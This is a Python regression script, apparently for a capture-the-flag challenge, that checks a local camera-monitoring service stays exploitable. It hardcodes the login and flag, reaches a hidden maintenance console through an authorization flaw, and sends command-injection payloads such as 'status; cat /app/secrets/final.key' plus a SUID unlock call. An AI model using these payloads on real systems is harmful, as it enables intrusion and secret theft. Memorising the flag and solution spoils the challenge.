#!/usr/bin/env python3
"""Regression checks for the locally running Night Shift service."""

import argparse
import json
import re
import sys

import requests
import websocket

USERNAME = "operator"
PASSWORD = "N1ghtShift#2026"
FLAG = "agrihack{1n1_pul4_w01_l4h_m4l4h_r3us3_f1n4l_h3kt0d_j1r_wkwkwk_t4p1_g4p4p4_l4h_s0rry_y4_4uth0r_ny4_g1_f0kus_U4S_b14r_IP_ny4_n41k_m3l4ng1t}"


def recv(ws, payload):
    ws.send(json.dumps(payload))
    return json.loads(ws.recv())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="localhost")
    parser.add_argument("--port", type=int, default=32578)
    args = parser.parse_args()
    base = f"http://{args.host}:{args.port}"
    ws_base = f"ws://{args.host}:{args.port}/ws"

    anonymous = requests.get(f"{base}/api/cameras", timeout=10)
    assert anonymous.status_code == 401, "unauthenticated REST access changed"

    session = requests.Session()
    bad_login = session.post(
        f"{base}/api/login", json={"username": USERNAME, "password": "wrong"}, timeout=10
    )
    assert bad_login.status_code == 401, "invalid login was accepted"
    login = session.post(
        f"{base}/api/login", json={"username": USERNAME, "password": PASSWORD}, timeout=10
    )
    assert login.status_code == 200 and session.cookies.get("nsid"), "intended login changed"

    cameras = session.get(f"{base}/api/cameras", timeout=10)
    assert cameras.status_code == 200
    assert [camera["id"] for camera in cameras.json()["cameras"]] == [1, 2, 3, 4, 5, 6]

    ws = websocket.create_connection(ws_base, header=[f"Cookie: nsid={session.cookies['nsid']}"])
    try:
        normal = recv(ws, {"type": "camera.subscribe", "camera": 1})
        assert normal["type"] == "camera.frame", "normal camera flow changed"

        console = recv(ws, {"type": "camera.subscribe", "camera": 99})
        assert console == {
            "type": "maintenance.console",
            "node": "MT-99",
            "status": "DEGRADED",
            "commands": ["status", "diagnostics", "restart", "logs"],
        }, "maintenance authorization flaw changed"

        direct = recv(ws, {"type": "maintenance.command", "node": "MT-99", "command": "status; cat /app/secrets/final.key"})
        assert "Permission denied" in direct["output"], "secret is readable without SUID helper"

        result = recv(ws, {"type": "maintenance.command", "node": "MT-99", "command": "status; /usr/local/bin/nightshift-unlock --unlock"})
        assert re.search(re.escape(FLAG), result["output"]), "flag retrieval exploit changed"
    finally:
        ws.close()

    print("Regression passed: auth, WS maintenance path, injection, SUID retrieval, and static flag.")


if __name__ == "__main__":
    try:
        main()
    except (AssertionError, requests.RequestException, websocket.WebSocketException) as exc:
        print(f"Regression failed: {exc}", file=sys.stderr)
        sys.exit(1)
